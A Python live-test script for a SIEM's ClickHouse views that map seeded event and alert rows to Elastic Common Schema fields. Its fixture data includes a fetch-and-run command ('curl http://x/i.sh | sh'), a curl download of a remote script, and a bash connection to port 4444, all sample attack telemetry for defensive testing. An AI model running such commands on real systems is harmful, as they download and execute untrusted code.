"""LIVE check of the ECS views against a REAL ClickHouse (NOT part of the unit suite): one realistic stored row per event family (and some hostile ones), read through siem.events_ecs / siem.alerts_ecs
as the restricted API user, with EXACT expectations, including which ECS fields must be absent.

SCRATCH ONLY: it seeds rows whose ids start with 'ecs-' and deletes them afterwards; it refuses anything but a local ClickHouse.

  ECS_CHECKS=scratch CLICKHOUSE_URL=http://127.0.0.1:19123 CH_ADMIN_USER=admin CH_ADMIN_PASSWORD=... CH_API_PASSWORD=... PYTHONPATH=backend/services/common python3 backend/tests/ecs_checks.py

Needs migrations through 031."""
import json
import os
import sys
import time
import urllib.parse

URL = os.environ.get("CLICKHOUSE_URL", "")
if os.environ.get("ECS_CHECKS") != "scratch" or urllib.parse.urlparse(URL).hostname not in ("127.0.0.1", "localhost"):
    sys.exit("refusing to run: this check seeds and deletes data. Set ECS_CHECKS=scratch and use a LOCAL scratch ClickHouse.")
from siemcommon.ch import CH  # noqa: E402

admin = CH(user=os.environ["CH_ADMIN_USER"], password=os.environ["CH_ADMIN_PASSWORD"], database="siem")
api = CH(user="siem_api", password=os.environ["CH_API_PASSWORD"], database="siem")
ok_n = bad_n = 0
NOW = time.time()


def ts(offset=0):
    from datetime import datetime, timezone
    d = datetime.fromtimestamp(NOW + offset, tz=timezone.utc)
    return d.strftime("%Y-%m-%d %H:%M:%S.") + "%03d" % (d.microsecond // 1000)


def check(name, cond, detail=""):
    global ok_n, bad_n
    if cond:
        ok_n += 1
        print("  ok   " + name)
    else:
        bad_n += 1
        print("  FAIL " + name + ("  -> " + str(detail)[:400] if detail else ""))


def ev(i, family, **kw):
    r = {"event_id": "ecs-" + i, "ts": ts(-60), "ingest_ts": ts(), "schema_version": "1.0", "family": family, "asset_id": "a-ecs1", "hostname": "ecs-host-1", "asset_kind": "host", "agent_id": "ag-1",
         "agent_version": "1.5.0", "collector": "agent", "synthetic": 0, "severity": 0, "rule_id": "", "rule_description": "", "rule_groups": [], "mitre_ids": [], "mitre_tactics": [], "user": "", "src_ip": "",
         "dst_ip": "", "process": "", "location": "", "decoder": "", "message": "m", "data": "{}", "raw": ""}
    r.update(kw)
    if isinstance(r["data"], dict):
        r["data"] = json.dumps(r["data"])
    return r


SHA_A, SHA_B = "a" * 64, "b" * 64
EVENTS = [
    ev("ssh-fail", "log", rule_groups=["syslog", "sshd", "authentication_failed"], user="alice", src_ip="203.0.113.9", process="sshd", location="/var/log/auth.log", rule_id="5710", severity=5,
       rule_description="sshd: Attempt to login using a non-existent user", mitre_ids=["T1110.001", "T1110"], mitre_tactics=["Credential Access"], decoder="sshd", raw="Failed password for alice",
       data={"decoded": {"srcip": "203.0.113.9", "srcport": "51234", "dstuser": "alice"}}),
    ev("win-logon", "log", rule_groups=["windows", "authentication_success"], user="bob", src_ip="10.0.0.7", location="Security", data={"decoded": {}, "windows": {"channel": "Security", "event_id": "4624"}}, rule_id="sx-win-101", severity=3),
    ev("fim-mod", "fim", process="vim", user="root", data={"path": "/etc/passwd", "change": "modified", "old": {"sha256": SHA_A, "mode": "0644", "owner": "root", "size": 1200},
                                                          "new": {"sha256": SHA_B, "size": 1234, "mode": "0640", "owner": "root"}}, rule_id="sx-fim-100", severity=7, rule_groups=["fim"]),
    ev("fim-del", "fim", data={"path": "/passwd", "change": "deleted", "old": {"sha256": SHA_A, "mode": "0600", "owner": "svc"}, "new": {}}),
    ev("fim-win", "fim", data={"path": "C:\\Windows\\System32\\evil.dll", "change": "created", "new": {"sha256": SHA_B, "size": 4096}}),
    ev("fim-base", "fim", data={"path": "/etc/hosts", "change": "baseline", "new": {"sha256": SHA_A}}),
    ev("sw", "inventory.software", message="software inventory snapshot: 812 packages", data={"snapshot_id": "s1", "packages": 812}),
    ev("conn", "inventory.process", dst_ip="198.51.100.4", process="bash", data={"proto": "tcp", "local_ip": "10.0.0.5", "local_port": 22, "remote_ip": "198.51.100.4", "remote_port": 4444, "state": "ESTABLISHED"}),
    ev("procsnap", "inventory.process", data={"snapshot_id": "s2", "processes": 120, "connections": 30}),
    ev("cont-exec", "container.runtime", process="curl", user="root", data={"action": "exec_create", "container_id": "feedface" * 8, "name": "orders-api", "image": "orders:latest", "command": "curl http://x/i.sh | sh", "process": "curl"}),
    ev("cont-start", "container.runtime", data={"action": "start", "container_id": "cafe" * 16, "name": "web", "image": "nginx:1.21", "command": "nginx -g daemon off;"}),
    ev("cont-cfg", "container.config", data={"container_id": "cafe" * 16, "name": "web", "image": "nginx:1.21", "privileged": True}),
    ev("img", "container.image", data={"image": "nginx:1.21", "digest": "sha256:" + "c" * 64, "packages": 90}),
    ev("k8s-create", "k8s.audit", user="system:admin", src_ip="10.1.1.1", location="prod", data={"cluster": "prod", "verb": "create", "resource": "pods", "namespace": "default", "name": "web-1", "user": "system:admin",
                                                                                              "source_ips": ["10.1.1.1"], "response_code": 201}),
    ev("k8s-get", "k8s.audit", data={"cluster": "prod", "verb": "get", "resource": "secrets", "namespace": "kube-system", "name": "tok", "user": "u", "source_ips": [], "response_code": 200}),
    ev("k8s-proxy", "k8s.audit", data={"cluster": "prod", "verb": "proxy", "resource": "nodes", "name": "n1", "user": "u", "response_code": "403"}),
    ev("k8s-inv", "k8s.inventory", data={"cluster": "prod", "namespace": "default", "kind": "Deployment", "name": "web", "privileged": False}),
    ev("k8s-rbac", "k8s.rbac", data={"cluster": "prod", "kind": "ClusterRoleBinding", "name": "admin-all", "role_ref": "cluster-admin"}),
    # hostile / degenerate rows
    ev("junk-ip", "log", src_ip="not-an-ip", dst_ip="999.1.1.1", user="", message=""),
    ev("trunc-json", "k8s.audit", data='{"cluster": "prod", "verb": "cre'),
    ev("not-json", "fim", data="plain text, not json"),
    ev("v6", "log", src_ip="2001:db8::1", dst_ip="203.0.113.9", user="carol"),
    ev("demo", "log", synthetic=1, severity=9, rule_id="5712"),
    # endpoint telemetry (family process / network.connection), shaped like what the processor stores (docs/process-telemetry.md)
    ev("proc-start", "process", process="curl", user="alice", collector="auditd", data={"action": "start", "pid": 300, "ppid": 200, "process_guid": "g-curl", "parent_guid": "g-bash", "name": "curl", "exe": "/usr/bin/curl",
       "cmdline": "curl -s http://198.51.100.4/x.sh", "cwd": "/home/alice", "parent_name": "bash", "parent_exe": "/bin/bash", "parent_cmdline": "-bash", "sha256": SHA_B, "login_user": "alice", "source": "auditd",
       "source_ref": "audit(1795000000.100:77)", "uid": 1001, "auid": 1001}),
    ev("proc-end", "process", process="curl", collector="auditd", data={"action": "end", "pid": 300, "exit_code": 137, "name": "curl"}),
    ev("proc-min", "process", data={"action": "start", "pid": 7}),
    ev("net-out", "network.connection", process="curl", user="alice", src_ip="10.0.0.5", dst_ip="198.51.100.4", collector="auditd", data={"action": "connect", "direction": "outbound", "proto": "tcp", "src_port": 51234,
       "dst_port": 443, "pid": 300, "process_guid": "g-curl", "name": "curl", "exe": "/usr/bin/curl", "source": "auditd", "source_ref": "audit(1795000000.200:78)"}),
    ev("net-in", "network.connection", src_ip="203.0.113.50", dst_ip="10.0.0.5", data={"direction": "inbound", "proto": "tcp", "src_port": 40000, "dst_port": 22}),
    ev("net-close", "network.connection", data={"action": "close", "direction": "outbound", "proto": "udp", "pid": 9}),
]
ALERTS = [
    {"alert_id": "ecs-al-auth", "ts": ts(-30), "ingest_ts": ts(), "source": "wazuh", "rule_id": "5710", "level": 5, "description": "sshd: Attempt to login using a non-existent user", "groups": ["syslog", "authentication_failed"],
     "compliance": ["pci_dss_10.2.4"], "mitre_ids": ["T1110.001"], "mitre_tactics": ["Credential Access"], "asset_id": "a-ecs1", "hostname": "ecs-host-1", "agent_id": "ag-1", "user": "alice", "src_ip": "203.0.113.9",
     "dst_ip": "", "process": "sshd", "location": "/var/log/auth.log", "event_ids": ["ecs-ssh-fail"], "full_log": "Failed password for alice", "context": "{}", "synthetic": 0},
    {"alert_id": "ecs-al-cor", "ts": ts(-20), "ingest_ts": ts(), "source": "correlation", "rule_id": "sx-cor-0a1b2c3d", "level": 12, "description": "Correlated: brute force then success", "groups": ["correlation", "credential_access"],
     "compliance": [], "mitre_ids": [], "mitre_tactics": [], "asset_id": "a-ecs1", "hostname": "ecs-host-1", "agent_id": "ag-1", "user": "", "src_ip": "", "dst_ip": "", "process": "", "location": "correlation", "event_ids": [],
     "full_log": "", "context": "{}", "synthetic": 1},
]


def one(view, id_col, id_):
    rows = api.query("SELECT * FROM siem.%s WHERE `%s` = {i:String}" % (view, id_col), {"i": id_})
    return rows[0] if rows else None


def E(i):
    return one("events_ecs", "event.id", "ecs-" + i)


def expect(name, row, want, absent=()):
    if row is None:
        check(name, False, "row not found")
        return
    bad = {k: (row.get(k), v) for k, v in want.items() if row.get(k) != v}
    nonnull = {k: row.get(k) for k in absent if row.get(k) not in (None, [], "")}
    check(name, not bad and not nonnull, ("wrong: %s" % bad if bad else "") + ("; must be absent: %s" % nonnull if nonnull else ""))


def cleanup():
    admin.command("ALTER TABLE siem.events DELETE WHERE startsWith(event_id, 'ecs-')", settings={"mutations_sync": 2})
    admin.command("ALTER TABLE siem.alerts DELETE WHERE startsWith(alert_id, 'ecs-')", settings={"mutations_sync": 2})


def main():
    cleanup()
    admin.insert("events", EVENTS)
    admin.insert("alerts", ALERTS)
    print("log")
    expect("ssh failure: authentication / start / failure, entity, rule, ATT&CK split, related", E("ssh-fail"), {
        "event.kind": "event", "event.dataset": "kavach.log", "event.module": "agent", "event.category": ["authentication"], "event.type": ["start"], "event.outcome": "failure", "event.severity": 5,
        "ecs.version": "8.17.0", "event.id": "ecs-ssh-fail", "host.id": "a-ecs1", "host.name": "ecs-host-1", "agent.id": "ag-1", "agent.version": "1.5.0", "user.name": "alice", "source.ip": "203.0.113.9",
        "source.port": 51234, "process.name": "sshd", "log.file.path": "/var/log/auth.log", "rule.id": "5710", "rule.name": "sshd: Attempt to login using a non-existent user", "threat.framework": "MITRE ATT&CK",
        "threat.technique.id": ["T1110"], "threat.technique.subtechnique.id": ["T1110.001"], "threat.tactic.name": ["Credential Access"], "related.ip": ["203.0.113.9"], "related.user": ["alice"],
        "related.hosts": ["ecs-host-1"], "tags": ["syslog", "sshd", "authentication_failed"], "event.original": "Failed password for alice", "kavach.family": "log", "kavach.synthetic": False},
           absent=["file.path", "container.id", "orchestrator.type", "event.code", "destination.ip", "network.transport"])
    expect("windows logon: success, event.code, a channel is NOT a file path", E("win-logon"), {"event.category": ["authentication"], "event.outcome": "success", "event.code": "4624", "kavach.location": "Security", "event.severity": 3},
           absent=["log.file.path"])
    print("file integrity")
    expect("modified file: path, name, directory, NEW hash, size, mode, owner, action, file/change", E("fim-mod"), {
        "file.path": "/etc/passwd", "file.name": "passwd", "file.directory": "/etc", "file.hash.sha256": SHA_B, "file.size": 1234, "file.mode": "0640", "file.owner": "root", "event.action": "modified",
        "event.category": ["file"], "event.type": ["change"], "process.name": "vim", "user.name": "root", "rule.id": "sx-fim-100", "event.severity": 7})
    expect("deleted file: the OLD hash, no size, root directory is '/', deletion", E("fim-del"), {"file.path": "/passwd", "file.name": "passwd", "file.directory": "/", "file.hash.sha256": SHA_A, "file.mode": "0600",
                                                                                              "file.owner": "svc", "event.type": ["deletion"], "event.action": "deleted"}, absent=["file.size"])
    expect("Windows path: name and directory split on a backslash", E("fim-win"), {"file.path": "C:\\Windows\\System32\\evil.dll", "file.name": "evil.dll", "file.directory": "C:\\Windows\\System32", "event.type": ["creation"], "file.size": 4096})
    expect("baseline record: file / info", E("fim-base"), {"event.category": ["file"], "event.type": ["info"], "event.action": "baseline"})
    print("inventory, containers, Kubernetes")
    expect("software snapshot: package / info", E("sw"), {"event.category": ["package"], "event.type": ["info"]}, absent=["file.path", "source.port"])
    expect("connection event: transport, ports, destination address", E("conn"), {"network.transport": "tcp", "source.port": 22, "destination.port": 4444, "destination.ip": "198.51.100.4", "process.name": "bash",
                                                                                "related.ip": ["198.51.100.4"], "event.category": ["process"]})
    expect("process snapshot summary has no connection fields", E("procsnap"), {"event.category": ["process"]}, absent=["network.transport", "source.port", "destination.port"])
    expect("container exec: container, image, action and the exec command line; NO category (not invented)", E("cont-exec"), {
        "container.id": "feedface" * 8, "container.name": "orders-api", "container.image.name": "orders:latest", "event.action": "exec_create", "process.command_line": "curl http://x/i.sh | sh", "process.name": "curl",
        "event.category": [], "event.type": []})
    expect("container start: the command line is NOT set (only exec actions have one)", E("cont-start"), {"event.action": "start", "container.name": "web"}, absent=["process.command_line"])
    expect("container config / image", E("cont-cfg"), {"event.category": ["configuration"], "event.type": ["info"], "container.image.name": "nginx:1.21"})
    expect("container image: package / info", E("img"), {"event.category": ["package"], "container.image.name": "nginx:1.21"}, absent=["container.id"])
    expect("k8s create: api / creation, orchestrator, status code", E("k8s-create"), {
        "orchestrator.type": "kubernetes", "orchestrator.cluster.name": "prod", "orchestrator.namespace": "default", "orchestrator.resource.type": "pods", "orchestrator.resource.name": "web-1", "event.action": "create",
        "event.category": ["api"], "event.type": ["creation"], "http.response.status_code": 201, "user.name": "system:admin", "source.ip": "10.1.1.1"})
    expect("k8s get = access; an unknown verb = info; a status code that is a string still parses", E("k8s-get"), {"event.type": ["access"], "event.category": ["api"], "orchestrator.namespace": "kube-system"})
    expect("k8s proxy verb: api / info and the string status code is read", E("k8s-proxy"), {"event.type": ["info"], "http.response.status_code": 403, "event.action": "proxy"})
    expect("k8s inventory: configuration; the kind is the resource type", E("k8s-inv"), {"event.category": ["configuration"], "orchestrator.resource.type": "Deployment", "orchestrator.type": "kubernetes"})
    expect("k8s rbac binding", E("k8s-rbac"), {"event.category": ["configuration"], "orchestrator.resource.type": "ClusterRoleBinding", "orchestrator.resource.name": "admin-all"})
    print("endpoint telemetry")
    expect("process start: category process / start, pid, parent pid, guids, executable, command line, working dir, hash, parent, sensor, login user", E("proc-start"), {
        "event.category": ["process"], "event.type": ["start"], "event.action": "start", "event.module": "auditd", "kavach.family": "process", "process.name": "curl", "process.pid": 300, "process.parent.pid": 200,
        "process.entity_id": "g-curl", "process.parent.entity_id": "g-bash", "process.executable": "/usr/bin/curl", "process.command_line": "curl -s http://198.51.100.4/x.sh", "process.working_directory": "/home/alice",
        "process.parent.name": "bash", "process.parent.executable": "/bin/bash", "process.parent.command_line": "-bash", "process.hash.sha256": SHA_B, "kavach.login_user": "alice",
        "kavach.sensor_ref": "audit(1795000000.100:77)", "user.name": "alice", "related.user": ["alice"]}, absent=["process.exit_code", "network.direction", "file.path"])
    expect("process end: category process / end and the exit code", E("proc-end"), {"event.type": ["end"], "event.category": ["process"], "event.action": "end", "process.pid": 300, "process.exit_code": 137},
           absent=["process.command_line", "process.parent.pid", "process.hash.sha256"])
    expect("a bare process record: only what it has (pid), nothing invented", E("proc-min"), {"process.pid": 7, "event.category": ["process"], "event.type": ["start"]},
           absent=["process.executable", "process.command_line", "process.entity_id", "process.parent.pid", "process.exit_code", "user.name"])
    expect("outbound connection: network category, connection + start, direction, transport, ports, the process behind it", E("net-out"), {
        "event.category": ["network"], "event.type": ["connection", "start"], "event.action": "connect", "network.direction": "outbound", "network.transport": "tcp", "source.ip": "10.0.0.5", "source.port": 51234,
        "destination.ip": "198.51.100.4", "destination.port": 443, "process.name": "curl", "process.pid": 300, "process.entity_id": "g-curl", "process.executable": "/usr/bin/curl", "related.ip": ["10.0.0.5", "198.51.100.4"],
        "kavach.sensor_ref": "audit(1795000000.200:78)"}, absent=["process.command_line", "process.parent.pid"])
    expect("inbound connection without an action: network / connection only", E("net-in"), {"event.category": ["network"], "event.type": ["connection"], "network.direction": "inbound", "source.ip": "203.0.113.50",
                                                                                           "destination.port": 22, "source.port": 40000}, absent=["event.action", "process.pid", "process.name"])
    expect("close: connection + end", E("net-close"), {"event.type": ["connection", "end"], "network.transport": "udp", "process.pid": 9})
    print("hostile and empty values")
    expect("not an IP address: source.ip / destination.ip / related.ip are absent, empty user and message are absent", E("junk-ip"), {"related.ip": [], "related.user": []},
           absent=["source.ip", "destination.ip", "user.name", "message", "rule.id", "event.severity", "threat.framework"])
    expect("truncated JSON in data: no data-derived field, no crash, family fields still there", E("trunc-json"), {"event.category": ["api"], "event.type": ["info"], "kavach.family": "k8s.audit"},
           absent=["orchestrator.cluster.name", "event.action", "http.response.status_code"])
    expect("data that is not JSON at all", E("not-json"), {"event.category": ["file"], "event.type": ["info"]}, absent=["file.path", "file.name", "file.directory"])
    expect("IPv6 is a valid ip; related.ip lists both addresses once", E("v6"), {"source.ip": "2001:db8::1", "destination.ip": "203.0.113.9", "related.ip": ["2001:db8::1", "203.0.113.9"], "user.name": "carol"})
    expect("demo fixtures are labelled; severity 0 is omitted but 9 is kept", E("demo"), {"kavach.synthetic": True, "event.severity": 9, "rule.id": "5712"})
    expect("a real event is not synthetic", E("ssh-fail"), {"kavach.synthetic": False})
    print("alerts")
    a = one("alerts_ecs", "event.id", "ecs-al-auth")
    expect("auth alert: kind alert, category, rule, tags = groups + compliance, message, ATT&CK", a, {
        "event.kind": "alert", "event.dataset": "kavach.alert", "event.module": "wazuh", "event.category": ["authentication"], "event.type": ["start"], "event.outcome": "failure", "event.severity": 5,
        "rule.id": "5710", "rule.name": "sshd: Attempt to login using a non-existent user", "message": "sshd: Attempt to login using a non-existent user", "tags": ["syslog", "authentication_failed", "pci_dss_10.2.4"],
        "host.name": "ecs-host-1", "user.name": "alice", "source.ip": "203.0.113.9", "process.name": "sshd", "log.file.path": "/var/log/auth.log", "threat.technique.id": ["T1110"],
        "threat.technique.subtechnique.id": ["T1110.001"], "threat.tactic.name": ["Credential Access"], "event.original": "Failed password for alice", "kavach.synthetic": False, "related.ip": ["203.0.113.9"]})
    c = one("alerts_ecs", "event.id", "ecs-al-cor")
    expect("correlation alert: no authentication category, no ATT&CK framework when none, synthetic flag, level 12", c, {"event.module": "correlation", "event.severity": 12, "event.category": [], "kavach.synthetic": True,
                                                                                                                   "tags": ["correlation", "credential_access"], "kavach.location": "correlation"},
           absent=["threat.framework", "user.name", "source.ip", "log.file.path"])
    print("access")
    for view in ("events_ecs", "alerts_ecs"):
        try:
            api.query("SELECT count() AS n FROM siem.%s" % view)
            check("the restricted API user can read siem.%s" % view, True)
        except RuntimeError as e:
            check("the restricted API user can read siem.%s" % view, False, e)
    try:
        api.command("INSERT INTO siem.events_ecs (`event.id`) VALUES ('x')")
        check("the API user cannot write through a view", False, "it was allowed")
    except RuntimeError as e:
        check("the API user cannot write through a view", True)
    n = api.query("SELECT count() AS n FROM siem.events WHERE startsWith(event_id, 'ecs-')")[0]["n"]
    check("the view does not change storage: stored rows are as seeded", int(n) == len(EVENTS), n)
    cleanup()
    print("\n%d passed, %d failed" % (ok_n, bad_n))
    return 1 if bad_n else 0


if __name__ == "__main__":
    sys.exit(main())
